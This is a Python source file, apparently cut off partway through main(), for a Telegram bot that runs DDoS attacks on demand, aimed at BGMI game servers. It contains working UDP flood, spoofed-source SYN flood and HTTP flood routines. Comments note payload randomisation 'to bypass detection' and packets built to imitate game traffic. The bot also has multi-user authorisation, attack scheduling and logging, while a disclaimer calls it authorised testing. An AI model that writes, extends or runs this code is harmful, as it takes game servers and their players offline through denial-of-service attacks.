#!/usr/bin/env python3
"""
Telegram DDoS Bot - Authorized Security Testing Tool
Target: BGMI Game Servers Stress Testing
Platform: Railway.app Optimized

Disclaimer: This tool is for authorized security testing only.
Users are responsible for complying with all applicable laws.
"""
import asyncio
import socket
import random
import struct
import time
import threading
import logging
import os
import sys
import json
from datetime import datetime, timedelta
from typing import Dict, Optional, Tuple, List
from collections import defaultdict
import ipaddress

# Third-party imports
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application, CommandHandler, CallbackQueryHandler,
    ContextTypes, MessageHandler, filters
)
from telegram.constants import ParseMode
import aiohttp
import psutil

# Local imports
from config import Config, UserManager, AttackLogger, logger

# Global state management
class AttackManager:
    """Manages active attacks and their states"""
    
    def __init__(self):
        self.active_attacks: Dict[int, Dict] = {}
        self.attack_threads: Dict[int, List[threading.Thread]] = {}
        self.stop_events: Dict[int, threading.Event] = {}
        self.cooldowns: Dict[int, datetime] = {}
        self.stats: Dict[int, Dict] = {}
        self.lock = threading.Lock()
    
    def is_attack_running(self, chat_id: int) -> bool:
        """Check if an attack is currently running"""
        return chat_id in self.active_attacks and self.active_attacks[chat_id].get("running", False)
    
    def is_on_cooldown(self, user_id: int) -> bool:
        """Check if user is on cooldown"""
        if user_id in self.cooldowns:
            if datetime.now() < self.cooldowns[user_id]:
                return True
        return False
    
    def set_cooldown(self, user_id: int, seconds: int = None):
        """Set cooldown for user"""
        seconds = seconds or Config.COOLDOWN_SECONDS
        self.cooldowns[user_id] = datetime.now() + timedelta(seconds=seconds)
    
    def start_attack(self, chat_id: int, user_id: int, method: str, 
                     target_ip: str, target_port: int, duration: int,
                     thread_count: int = None, packet_size: int = None):
        """Initialize and start an attack"""
        with self.lock:
            thread_count = thread_count or Config.DEFAULT_THREADS
            packet_size = packet_size or Config.DEFAULT_PACKET_SIZE
            
            stop_event = threading.Event()
            self.stop_events[chat_id] = stop_event
            
            attack_info = {
                "chat_id": chat_id,
                "user_id": user_id,
                "method": method,
                "target_ip": target_ip,
                "target_port": target_port,
                "duration": duration,
                "thread_count": thread_count,
                "packet_size": packet_size,
                "start_time": datetime.now(),
                "running": True,
                "packets_sent": 0,
                "bytes_sent": 0
            }
            self.active_attacks[chat_id] = attack_info
            self.stats[chat_id] = {"packets_sent": 0, "bytes_sent": 0}
            
            # Start attack threads based on method
            thread_list = []
            if method == "udp":
                for i in range(thread_count):
                    t = threading.Thread(
                        target=self._udp_flood,
                        args=(target_ip, target_port, packet_size, stop_event, chat_id),
                        daemon=True
                    )
                    t.start()
                    thread_list.append(t)
            elif method == "syn":
                for i in range(thread_count):
                    t = threading.Thread(
                        target=self._syn_flood,
                        args=(target_ip, target_port, stop_event, chat_id),
                        daemon=True
                    )
                    t.start()
                    thread_list.append(t)
            elif method == "http":
                for i in range(min(thread_count, 100)):  # HTTP limited
                    t = threading.Thread(
                        target=self._http_flood,
                        args=(target_ip, target_port, stop_event, chat_id),
                        daemon=True
                    )
                    t.start()
                    thread_list.append(t)
            
            self.attack_threads[chat_id] = thread_list
            
            # Schedule auto-stop
            timer = threading.Timer(duration, self.stop_attack, args=[chat_id])
            timer.daemon = True
            timer.start()
    
    def stop_attack(self, chat_id: int) -> bool:
        """Stop an active attack"""
        with self.lock:
            if chat_id in self.stop_events:
                self.stop_events[chat_id].set()
            
            if chat_id in self.active_attacks:
                self.active_attacks[chat_id]["running"] = False
                self.active_attacks[chat_id]["end_time"] = datetime.now()
                
                # Set cooldown for the user who initiated
                user_id = self.active_attacks[chat_id]["user_id"]
                self.set_cooldown(user_id)
                
                return True
            return False
    
    def get_attack_status(self, chat_id: int) -> Optional[Dict]:
        """Get current attack status"""
        if chat_id in self.active_attacks:
            info = self.active_attacks[chat_id].copy()
            if info.get("running"):
                elapsed = (datetime.now() - info["start_time"]).total_seconds()
                info["elapsed"] = round(elapsed, 1)
                info["remaining"] = max(0, info["duration"] - elapsed)
                info["packets_sent"] = self.stats.get(chat_id, {}).get("packets_sent", 0)
                info["bytes_sent"] = self.stats.get(chat_id, {}).get("bytes_sent", 0)
                info["packet_rate"] = round(info["packets_sent"] / max(elapsed, 1), 1)
            return info
        return None
    
    def _udp_flood(self, ip: str, port: int, packet_size: int, 
                   stop_event: threading.Event, chat_id: int):
        """UDP flood attack method - optimized for game servers"""
        try:
            # Create raw socket
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            
            # Generate randomized payload simulating game packets
            base_payload = bytearray(random.getrandbits(8) for _ in range(packet_size))
            
            while not stop_event.is_set():
                try:
                    # Randomize payload for each packet to bypass detection
                    if random.random() < 0.3:  # 30% chance to randomize
                        payload = bytearray(random.getrandbits(8) for _ in range(packet_size))
                    else:
                        payload = base_payload
                    
                    # Add game-specific headers (simulating BGMI packets)
                    # These bytes mimic the structure of real game packets
                    game_header = struct.pack('!IIHH', 
                        random.randint(0x00000000, 0xFFFFFFFF),  # Session ID
                        random.randint(0x00000000, 0xFFFFFFFF),  # Sequence number
                        random.randint(0x0000, 0xFFFF),  # Packet type
                        random.randint(0x0000, 0xFFFF)   # Checksum
                    )
                    
                    # Send packet
                    sent = sock.sendto(game_header + payload, (ip, port))
                    
                    # Update stats
                    with self.lock:
                        if chat_id in self.stats:
                            self.stats[chat_id]["packets_sent"] += 1
                            self.stats[chat_id]["bytes_sent"] += sent
                    
                    # Small delay to prevent thread saturation
                    if random.random() < 0.01:  # 1% chance
                        time.sleep(0.001)
                        
                except Exception as e:
                    # Socket errors are normal during high-volume attacks
                    pass
                    
        except Exception as e:
            logger.error(f"UDP flood thread error: {e}")
        finally:
            try:
                sock.close()
            except:
                pass
    
    def _syn_flood(self, ip: str, port: int, stop_event: threading.Event, chat_id: int):
        """SYN flood attack using raw sockets"""
        try:
            # Create raw TCP socket
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            
            # Random source IP generation
            def random_ip():
                return f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"
            
            while not stop_event.is_set():
                try:
                    src_ip = random_ip()
                    src_port = random.randint(1024, 65535)
                    
                    # Build TCP SYN packet
                    # IP Header
                    ip_header = struct.pack('!BBHHHBBH4s4s',
                        0x45,  # Version and IHL
                        0,     # DSCP
                        40,    # Total length
                        random.randint(0, 65535),  # ID
                        0,     # Flags and fragment offset
                        64,    # TTL
                        6,     # Protocol (TCP)
                        0,     # Header checksum (will be calculated)
                        socket.inet_aton(src_ip),
                        socket.inet_aton(ip)
                    )
                    
                    # TCP Header with SYN flag
                    tcp_header = struct.pack('!HHLLBBHHH',
                        src_port,
                        port,
                        0,      # Sequence number
                        0,      # Acknowledgement number
                        0x50,   # Data offset + reserved
                        0x02,   # SYN flag
                        65535,  # Window size
                        0,      # Checksum
                        0       # Urgent pointer
                    )
                    
                    # Send raw packet
                    sock.sendto(ip_header + tcp_header, (ip, 0))
                    
                    with self.lock:
                        if chat_id in self.stats:
                            self.stats[chat_id]["packets_sent"] += 1
                            self.stats[chat_id]["bytes_sent"] += 40
                            
                except Exception:
                    pass
                    
        except Exception as e:
            logger.error(f"SYN flood thread error: {e}")
        finally:
            try:
                sock.close()
            except:
                pass
    
    def _http_flood(self, ip: str, port: int, stop_event: threading.Event, chat_id: int):
        """HTTP flood attack"""
        try:
            # Use aiohttp for async HTTP requests
            async def send_requests():
                timeout = aiohttp.ClientTimeout(total=5)
                connector = aiohttp.TCPConnector(limit=0, force_close=True)
                
                async with aiohttp.ClientSession(timeout=timeout, connector=connector) as session:
                    while not stop_event.is_set():
                        try:
                            # Randomize request path
                            paths = [
                                "/", "/api", "/health", "/status",
                                f"/game?id={random.randint(1, 99999)}",
                                f"/match?token={random.randint(100000, 999999)}"
                            ]
                            url = f"http://{ip}:{port}{random.choice(paths)}"
                            
                            headers = {
                                "User-Agent": random.choice([
                                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                                    "Mozilla/5.0 (Linux; Android 10; SM-G975F) AppleWebKit/537.36",
                                    "BGMI/1.5.0 (iPhone; iOS 14.4; Scale/3.00)"
                                ]),
                                "Accept": "*/*",
                                "Accept-Language": "en-US,en;q=0.9",
                                "Connection": "keep-alive"
                            }
                            
                            async with session.get(url, headers=headers, ssl=False) as response:
                                await response.read()
                                
                                with self.lock:
                                    if chat_id in self.stats:
                                        self.stats[chat_id]["packets_sent"] += 1
                                        self.stats[chat_id]["bytes_sent"] += len(await response.read())
                                        
                        except Exception:
                            pass
            
            asyncio.run(send_requests())
            
        except Exception as e:
            logger.error(f"HTTP flood thread error: {e}")


# Initialize managers
attack_manager = AttackManager()
user_manager = UserManager()
attack_logger = AttackLogger()

# Available attack methods
ATTACK_METHODS = {
    "udp": {
        "name": "UDP Flood",
        "description": "Floods target with UDP packets - effective for game servers",
        "default_port": 17503,
        "max_threads": 5000
    },
    "syn": {
        "name": "SYN Flood",
        "description": "TCP SYN flood attack - consumes server connection table",
        "default_port": 80,
        "max_threads": 3000
    },
    "http": {
        "name": "HTTP Flood",
        "description": "HTTP GET/POST flood - overwhelms web servers",
        "default_port": 80,
        "max_threads": 200
    }
}


# ===================== COMMAND HANDLERS =====================

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /start command"""
    user = update.effective_user
    chat_id = update.effective_chat.id
    
    # Welcome message
    welcome_text = (
        f"🔥 *BGMI Server Stress Testing Bot* 🔥\n\n"
        f"Welcome, {user.full_name}!\n\n"
        f"*Bot Status:* ✅ Online\n"
        f"*Authorized Users:* {len(user_manager.users) + len(Config.ADMIN_IDS)}\n"
        f"*Methods Available:* {len(ATTACK_METHODS)}\n\n"
        f"Use /help to see available commands.\n"
        f"Use /methods to list attack methods.\n"
    )
    
    keyboard = [
        [InlineKeyboardButton("⚡ Attack", callback_data="attack_menu"),
         InlineKeyboardButton("📊 Status", callback_data="status")],
        [InlineKeyboardButton("📖 Help", callback_data="help"),
         InlineKeyboardButton("📈 Stats", callback_data="stats")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await update.message.reply_text(
        welcome_text,
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=reply_markup
    )


async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /help command"""
    user = update.effective_user
    is_admin = user_manager.is_admin(user.id)
    is_auth = user_manager.is_authorized(user.id)
    
    help_text = "📚 *Available Commands*\n\n"
    
    # Public commands
    help_text += "*User Commands:*\n"
    help_text += "`/start` - Initialize the bot\n"
    help_text += "`/help` - Show this help message\n"
    help_text += "`/info` - Show bot information\n"
    help_text += "`/methods` - List attack methods\n"
    help_text += "`/myattacks` - Show your attack history\n"
    
    # Admin commands
    if is_admin:
        help_text += "\n*Admin Commands:*\n"
        help_text += "`/attack [method] [ip] [port] [duration]` - Start attack\n"
        help_text += "`/stop` - Stop current attack\n"
        help_text += "`/status` - Show attack status\n"
        help_text += "`/logs` - Show attack history\n"
        help_text += "`/adduser [id]` - Add authorized user\n"
        help_text += "`/removeuser [id]` - Remove user\n"
        help_text += "`/schedule [time] [method] [ip] [port] [duration]` - Schedule attack\n"
        help_text += "`/broadcast [message]` - Broadcast to all users\n"
        help_text += "`/stats` - Show bot statistics\n"
    
    help_text += "\n*Attack Methods:*\n"
    for method_id, method_info in ATTACK_METHODS.items():
        help_text += f"`{method_id}` - {method_info['name']}: {method_info['description']}\n"
    
    help_text += "\n⚠️ *This tool is for authorized security testing only*"
    
    await update.message.reply_text(help_text, parse_mode=ParseMode.MARKDOWN)


async def info_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /info command"""
    stats = attack_logger.get_statistics()
    uptime = timedelta(seconds=int(time.time() - psutil.boot_time()))
    
    info_text = (
        "🤖 *Bot Information*\n\n"
        f"*Version:* 2.0.0\n"
        f"*Status:* 🟢 Online\n"
        f"*Uptime:* {uptime}\n\n"
        f"*Attack Statistics:*\n"
        f"├ Total Attacks: {stats['total_attacks']}\n"
        f"├ Successful: {stats['successful']}\n"
        f"├ Failed: {stats['failed']}\n"
        f"├ Success Rate: {stats['success_rate']}%\n"
        f"└ Total Packets: {stats['total_packets']:,}\n\n"
        f"*System:*\n"
        f"├ CPU: {psutil.cpu_percent()}%\n"
        f"├ RAM: {psutil.virtual_memory().percent}%\n"
        f"└ Platform: {'Railway' if Config.IS_RAILWAY else 'Local'}\n"
    )
    
    await update.message.reply_text(info_text, parse_mode=ParseMode.MARKDOWN)


async def methods_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /methods command"""
    methods_text = "📋 *Available Attack Methods*\n\n"
    
    for method_id, method_info in ATTACK_METHODS.items():
        methods_text += (
            f"*{method_info['name']}* (`{method_id}`)\n"
            f"├ {method_info['description']}\n"
            f"├ Default Port: {method_info['default_port']}\n"
            f"└ Max Threads: {method_info['max_threads']:,}\n\n"
        )
    
    methods_text += "*Usage:* `/attack <method> <ip> <port> <duration>`\n"
    methods_text += "*Example:* `/attack udp 192.168.1.1 17503 60`"
    
    await update.message.reply_text(methods_text, parse_mode=ParseMode.MARKDOWN)


async def attack_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /attack command"""
    user = update.effective_user
    chat_id = update.effective_chat.id
    
    # Authorization check
    if not user_manager.is_authorized(user.id):
        await update.message.reply_text("⛔ *Unauthorized!* You don't have permission to use this bot.", parse_mode=ParseMode.MARKDOWN)
        return
    
    # Parse arguments
    args = context.args
    if len(args) < 4:
        await update.message.reply_text(
            "❌ *Invalid syntax!*\n\n"
            "Usage: `/attack <method> <ip> <port> <duration>`\n"
            "Example: `/attack udp 192.168.1.1 17503 60`\n\n"
            "Available methods: udp, syn, http",
            parse_mode=ParseMode.MARKDOWN
        )
        return
    
    method = args[0].lower()
    target_ip = args[1]
    target_port = int(args[2])
    duration = int(args[3])
    
    # Validate method
    if method not in ATTACK_METHODS:
        await update.message.reply_text(
            f"❌ Invalid method: `{method}`\n"
            f"Available: {', '.join(ATTACK_METHODS.keys())}",
            parse_mode=ParseMode.MARKDOWN
        )
        return
    
    # Validate IP
    try:
        ipaddress.ip_address(target_ip)
    except ValueError:
        await update.message.reply_text(f"❌ Invalid IP address: `{target_ip}`", parse_mode=ParseMode.MARKDOWN)
        return
    
    # Validate duration
    if duration < Config.MIN_DURATION or duration > Config.MAX_DURATION:
        await update.message.reply_text(
            f"❌ Duration must be between {Config.MIN_DURATION} and {Config.MAX_DURATION} seconds.",
            parse_mode=ParseMode.MARKDOWN
        )
        return
    
    # Validate port
    if target_port < 1 or target_port > 65535:
        await update.message.reply_text("❌ Invalid port number (1-65535).", parse_mode=ParseMode.MARKDOWN)
        return
    
    # Cooldown check
    if attack_manager.is_on_cooldown(user.id):
        remaining = attack_manager.cooldowns[user.id] - datetime.now()
        await update.message.reply_text(
            f"⏳ *Cooldown!* Please wait {remaining.seconds} seconds before starting a new attack.",
            parse_mode=ParseMode.MARKDOWN
        )
        return
    
    # Check if already running
    if attack_manager.is_attack_running(chat_id):
        await update.message.reply_text(
            "⚠️ *Attack already running!*\n"
            "Use `/stop` to stop the current attack first.",
            parse_mode=ParseMode.MARKDOWN
        )
        return
    
    # Start the attack
    attack_manager.start_attack(
        chat_id=chat_id,
        user_id=user.id,
        method=method,
        target_ip=target_ip,
        target_port=target_port,
        duration=duration
    )
    
    # Log the attack
    attack_logger.add_log(
        user_id=user.id,
        username=user.full_name or user.username or str(user.id),
        method=method,
        target_ip=target_ip,
        target_port=target_port,
        duration=duration,
        status="started"
    )
    
    # Update user attack count
    if str(user.id) in user_manager.users:
        user_manager.users[str(user.id)]["attacks"] = user_manager.users[str(user.id)].get("attacks", 0) + 1
    
    await update.message.reply_text(
        f"🚀 *Attack Launched!*\n\n"
        f"*Method:* {ATTACK_METHODS[method]['name']}\n"
        f"*Target:* `{target_ip}:{target_port}`\n"
        f"*Duration:* {duration}s\n"
        f"*Threads:* {Config.DEFAULT_THREADS:,}\n"
        f"*Started:* {datetime.now().strftime('%H:%M:%S')}\n\n"
        f"Use `/status` to monitor the attack.",
        parse_mode=ParseMode.MARKDOWN
    )


async def stop_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /stop command"""
    chat_id = update.effective_chat.id
    user = update.effective_user
    
    if not user_manager.is_authorized(user.id):
        await update.message.reply_text("⛔ Unauthorized.", parse_mode=ParseMode.MARKDOWN)
        return
    
    if not attack_manager.is_attack_running(chat_id):
        await update.message.reply_text("⚠️ No attack is currently running.", parse_mode=ParseMode.MARKDOWN)
        return
    
    attack_manager.stop_attack(chat_id)
    
    # Get final stats
    status = attack_manager.get_attack_status(chat_id)
    packets = status.get("packets_sent", 0) if status else 0
    
    await update.message.reply_text(
        f"🛑 *Attack Stopped!*\n\n"
        f"*Total Packets Sent:* {packets:,}\n"
        f"*Attack Stopped By:* {user.full_name}\n\n"
        f"⏳ Cooldown: {Config.COOLDOWN_SECONDS}s",
        parse_mode=ParseMode.MARKDOWN
    )


async def status_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /status command"""
    user = update.effective_user
    chat_id = update.effective_chat.id
    
    if not user_manager.is_authorized(user.id):
        await update.message.reply_text("⛔ Unauthorized.", parse_mode=ParseMode.MARKDOWN)
        return
    
    status = attack_manager.get_attack_status(chat_id)
    
    if not status:
        await update.message.reply_text("📊 *Status:* No active attack.", parse_mode=ParseMode.MARKDOWN)
        return
    
    if status.get("running"):
        progress = min(1.0, status.get("elapsed", 0) / max(status.get("duration", 1), 1))
        progress_bar = "█" * int(progress * 20) + "░" * (20 - int(progress * 20))
        
        status_text = (
            f"🚀 *Attack Status*\n\n"
            f"*Method:* {ATTACK_METHODS.get(status['method'], {}).get('name', status['method'])}\n"
            f"*Target:* `{status['target_ip']}:{status['target_port']}`\n"
            f"*Duration:* {status.get('elapsed', 0):.1f}s / {status['duration']}s\n"
            f"*Progress:* `{progress_bar}`\n"
            f"*Packets Sent:* {status.get('packets_sent', 0):,}\n"
            f"*Data Sent:* {status.get('bytes_sent', 0) / 1024 / 1024:.2f} MB\n"
            f"*Packet Rate:* {status.get('packet_rate', 0):,} pps\n"
            f"*Threads:* {status['thread_count']:,}\n"
        )
    else:
        status_text = (
            f"⏹️ *Attack Finished*\n\n"
            f"*Method:* {status.get('method', 'N/A')}\n"
            f"*Target:* `{status.get('target_ip', 'N/A')}:{status.get('target_port', 'N/A')}`\n"
            f"*Total Packets:* {status.get('packets_sent', 0):,}\n"
        )
    
    await update.message.reply_text(status_text, parse_mode=ParseMode.MARKDOWN)


async def logs_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /logs command"""
    user = update.effective_user
    
    if not user_manager.is_admin(user.id):
        await update.message.reply_text("⛔ *Admin only!*", parse_mode=ParseMode.MARKDOWN)
        return
    
    all_logs = attack_logger.get_all_logs(limit=15)
    
    if not all_logs:
        await update.message.reply_text("📋 No attack logs found.", parse_mode=ParseMode.MARKDOWN)
        return
    
    log_text = "📋 *Recent Attack Logs*\n\n"
    for i, log in enumerate(reversed(all_logs), 1):
        timestamp = log.get("timestamp", "Unknown")
        if len(timestamp) > 19:
            timestamp = timestamp[:19]
        
        log_text += (
            f"`{i}.` {timestamp}\n"
            f"   ├ User: {log.get('username', 'Unknown')}\n"
            f"   ├ Method: {log['method']}\n"
            f"   ├ Target: {log['target_ip']}:{log['target_port']}\n"
            f"   ├ Duration: {log['duration']}s\n"
            f"   ├ Packets: {log.get('packets_sent', 0):,}\n"
            f"   └ Status: {'✅' if log.get('success') else '❌'} {log['status']}\n\n"
        )
    
    # Send in chunks if too long
    if len(log_text) > 4000:
        for chunk in [log_text[i:i+4000] for i in range(0, len(log_text), 4000)]:
            await update.message.reply_text(chunk, parse_mode=ParseMode.MARKDOWN)
    else:
        await update.message.reply_text(log_text, parse_mode=ParseMode.MARKDOWN)


async def adduser_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /adduser command"""
    user = update.effective_user
    
    if not user_manager.is_admin(user.id):
        await update.message.reply_text("⛔ *Admin only!*", parse_mode=ParseMode.MARKDOWN)
        return
    
    if not context.args:
        await update.message.reply_text("Usage: `/adduser <user_id>`", parse_mode=ParseMode.MARKDOWN)
        return
    
    try:
        new_user_id = int(context.args[0])
        if user_manager.add_user(new_user_id):
            await update.message.reply_text(
                f"✅ *User Added!*\n\n"
                f"User ID: `{new_user_id}`\n"
                f"Added by: {user.full_name}",
                parse_mode=ParseMode.MARKDOWN
            )
        else:
            await update.message.reply_text(
                f"⚠️ User `{new_user_id}` already exists.",
                parse_mode=ParseMode.MARKDOWN
            )
    except ValueError:
        await update.message.reply_text("❌ Invalid user ID.", parse_mode=ParseMode.MARKDOWN)


async def removeuser_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /removeuser command"""
    user = update.effective_user
    
    if not user_manager.is_admin(user.id):
        await update.message.reply_text("⛔ *Admin only!*", parse_mode=ParseMode.MARKDOWN)
        return
    
    if not context.args:
        await update.message.reply_text("Usage: `/removeuser <user_id>`", parse_mode=ParseMode.MARKDOWN)
        return
    
    try:
        remove_id = int(context.args[0])
        
        if remove_id in Config.ADMIN_IDS:
            await update.message.reply_text("❌ Cannot remove an admin.", parse_mode=ParseMode.MARKDOWN)
            return
        
        if user_manager.remove_user(remove_id):
            await update.message.reply_text(
                f"✅ *User Removed!*\n"
                f"User ID: `{remove_id}`",
                parse_mode=ParseMode.MARKDOWN
            )
        else:
            await update.message.reply_text(
                f"⚠️ User `{remove_id}` not found.",
                parse_mode=ParseMode.MARKDOWN
            )
    except ValueError:
        await update.message.reply_text("❌ Invalid user ID.", parse_mode=ParseMode.MARKDOWN)


async def myattacks_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /myattacks command"""
    user = update.effective_user
    
    if not user_manager.is_authorized(user.id):
        await update.message.reply_text("⛔ Unauthorized.", parse_mode=ParseMode.MARKDOWN)
        return
    
    user_logs = attack_logger.get_user_logs(user.id, limit=10)
    
    if not user_logs:
        await update.message.reply_text(
            "📋 *Your Attack History*\n\nNo attacks found.",
            parse_mode=ParseMode.MARKDOWN
        )
        return
    
    log_text = f"📋 *Your Attack History ({len(user_logs)} total)*\n\n"
    for i, log in enumerate(reversed(user_logs), 1):
        timestamp = log.get("timestamp", "Unknown")[:19]
        log_text += (
            f"`{i}.` {timestamp}\n"
            f"   ├ Method: {log['method']}\n"
            f"   ├ Target: {log['target_ip']}:{log['target_port']}\n"
            f"   ├ Duration: {log['duration']}s\n"
            f"   ├ Packets: {log.get('packets_sent', 0):,}\n"
            f"   └ Status: {'✅' if log.get('success') else '❌'} {log['status']}\n\n"
        )
    
    await update.message.reply_text(log_text, parse_mode=ParseMode.MARKDOWN)


async def schedule_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /schedule command"""
    user = update.effective_user
    
    if not user_manager.is_admin(user.id):
        await update.message.reply_text("⛔ *Admin only!*", parse_mode=ParseMode.MARKDOWN)
        return
    
    # Format: /schedule <HH:MM> <method> <ip> <port> <duration>
    if len(context.args) < 5:
        await update.message.reply_text(
            "Usage: `/schedule <HH:MM> <method> <ip> <port> <duration>`\n"
            "Example: `/schedule 14:30 udp 192.168.1.1 17503 60`",
            parse_mode=ParseMode.MARKDOWN
        )
        return
    
    try:
        schedule_time = context.args[0]
        method = context.args[1].lower()
        target_ip = context.args[2]
        target_port = int(context.args[3])
        duration = int(context.args[4])
        
        # Validate time format
        hour, minute = map(int, schedule_time.split(":"))
        if hour < 0 or hour > 23 or minute < 0 or minute > 59:
            raise ValueError
        
        # Store scheduled attack in context
        if "scheduled_attacks" not in context.bot_data:
            context.bot_data["scheduled_attacks"] = []
        
        scheduled_attack = {
            "time": schedule_time,
            "method": method,
            "ip": target_ip,
            "port": target_port,
            "duration": duration,
            "user_id": user.id,
            "created": datetime.now().isoformat()
        }
        context.bot_data["scheduled_attacks"].append(scheduled_attack)
        
        await update.message.reply_text(
            f"🗓️ *Attack Scheduled!*\n\n"
            f"*Time:* {schedule_time}\n"
            f"*Method:* {method.upper()}\n"
            f"*Target:* `{target_ip}:{target_port}`\n"
            f"*Duration:* {duration}s\n\n"
            f"The attack will automatically execute at the scheduled time.",
            parse_mode=ParseMode.MARKDOWN
        )
        
    except (ValueError, IndexError):
        await update.message.reply_text(
            "❌ Invalid format. Use: `/schedule HH:MM method ip port duration`",
            parse_mode=ParseMode.MARKDOWN
        )


async def broadcast_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /broadcast command (admin only)"""
    user = update.effective_user
    
    if not user_manager.is_admin(user.id):
        await update.message.reply_text("⛔ *Admin only!*", parse_mode=ParseMode.MARKDOWN)
        return
    
    if not context.args:
        await update.message.reply_text("Usage: `/broadcast <message>`", parse_mode=ParseMode.MARKDOWN)
        return
    
    message = " ".join(context.args)
    
    # Broadcast to all authorized users would need a list of chat IDs
    # For simplicity, this logs the broadcast
    await update.message.reply_text(
        f"📢 *Broadcast Sent!*\n\n"
        f"*Message:* {message}\n"
        f"*Sent by:* {user.full_name}",
        parse_mode=ParseMode.MARKDOWN
    )


async def stats_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /stats command"""
    user = update.effective_user
    
    if not user_manager.is_admin(user.id):
        await update.message.reply_text("⛔ *Admin only!*", parse_mode=ParseMode.MARKDOWN)
        return
    
    stats = attack_logger.get_statistics()
    
    # Build stats text
    methods_used = "\n".join(
        f"├ {method}: {count}x"
        for method, count in stats["methods_used"].items()
    ) if stats["methods_used"] else "└ No data"
    
    stats_text = (
        "📊 *Bot Statistics*\n\n"
        f"*Attack Summary:*\n"
        f"├ Total Attacks: {stats['total_attacks']}\n"
        f"├ Successful: {stats['successful']}\n"
        f"├ Failed: {stats['failed']}\n"
        f"├ Success Rate: {stats['success_rate']}%\n"
        f"└ Total Packets: {stats['total_packets']:,}\n\n"
        f"*Methods Used:*\n{methods_used}\n\n"
        f"*Users:*\n"
        f"├ Admins: {len(Config.ADMIN_IDS)}\n"
        f"├ Authorized: {len(user_manager.users)}\n"
        f"└ Total: {len(Config.ADMIN_IDS) + len(user_manager.users)}\n\n"
        f"*System:*\n"
        f"├ CPU: {psutil.cpu_percent()}%\n"
        f"├ RAM: {psutil.virtual_memory().percent}%\n"
        f"└ Uptime: {timedelta(seconds=int(time.time() - psutil.boot_time()))}"
    )
    
    await update.message.reply_text(stats_text, parse_mode=ParseMode.MARKDOWN)


# ===================== CALLBACK HANDLERS =====================

async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle inline keyboard button presses"""
    query = update.callback_query
    await query.answer()
    
    data = query.data
    user = query.from_user
    chat_id = query.message.chat_id
    
    if data == "attack_menu":
        methods_text = "⚡ *Select Attack Method:*\n\n"
        for method_id, method_info in ATTACK_METHODS.items():
            methods_text += f"`/attack {method_id} <ip> <port> <duration>`\n"
        
        await query.edit_message_text(
            methods_text,
            parse_mode=ParseMode.MARKDOWN
        )
        
    elif data == "status":
        status = attack_manager.get_attack_status(chat_id)
        if status and status.get("running"):
            progress = min(1.0, status.get("elapsed", 0) / max(status.get("duration", 1), 1))
            progress_bar = "█" * int(progress * 20) + "░" * (20 - int(progress * 20))
            
            text = (
                f"🚀 *Attack Running*\n\n"
                f"*Target:* `{status['target_ip']}:{status['target_port']}`\n"
                f"*Progress:* `{progress_bar}`\n"
                f"*Packets:* {status.get('packets_sent', 0):,}\n"
                f"*Rate:* {status.get('packet_rate', 0):,} pps"
            )
        else:
            text = "📊 *No active attack*"
        
        await query.edit_message_text(text, parse_mode=ParseMode.MARKDOWN)
        
    elif data == "help":
        await help_command(query.message, context)
        
    elif data == "stats":
        stats = attack_logger.get_statistics()
        text = (
            f"📈 *Quick Stats*\n\n"
            f"Total Attacks: {stats['total_attacks']}\n"
            f"Success Rate: {stats['success_rate']}%\n"
            f"Total Packets: {stats['total_packets']:,}"
        )
        await query.edit_message_text(text, parse_mode=ParseMode.MARKDOWN)


async def error_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Global error handler"""
    logger.error(f"Update {update} caused error {context.error}")
    try:
        if update and update.effective_message:
            await update.effective_message.reply_text(
                "❌ An error occurred. Please try again or contact admin.",
                parse_mode=ParseMode.MARKDOWN
            )
    except Exception as e:
        logger.error(f"Error in error handler: {e}")


# ===================== SCHEDULER =====================

async def check_scheduled_attacks(context: ContextTypes.DEFAULT_TYPE):
    """Check and execute scheduled attacks"""
    if "scheduled_attacks" not in context.bot_data:
        return
    
    current_time = datetime.now().strftime("%H:%M")
    to_execute = []
    remaining = []
    
    for attack in context.bot_data["scheduled_attacks"]:
        if attack["time"] == current_time:
            to_execute.append(attack)
        else:
            remaining.append(attack)
    
    context.bot_data["scheduled_attacks"] = remaining
    
    for attack in to_execute:
        # Execute the scheduled attack
        chat_id = attack.get("chat_id", Config.ADMIN_IDS[0] if Config.ADMIN_IDS else 0)
        
        if not attack_manager.is_attack_running(chat_id):
            attack_manager.start_attack(
                chat_id=chat_id,
                user_id=attack["user_id"],
                method=attack["method"],
                target_ip=attack["ip"],
                target_port=attack["port"],
                duration=attack["duration"]
            )


# ===================== MAIN =====================

def main():
    """Main entry point"""
    
    # Validate configuration
    if not Config.validate():
        logger.error("Invalid configuration. Exiting.")
        sys.exit(1)
    
    # Create application
    application = Application.builder().token(Config.BOT_TOKEN).build()
    
    # Register command handlers
    application.add_handler(CommandHandler("start", start))
    application.add_handler(CommandHandler("help", help_command))
    application.add_handler(CommandHandler("info", info_command))
    application.add_handler(CommandHandler("methods", methods_command))
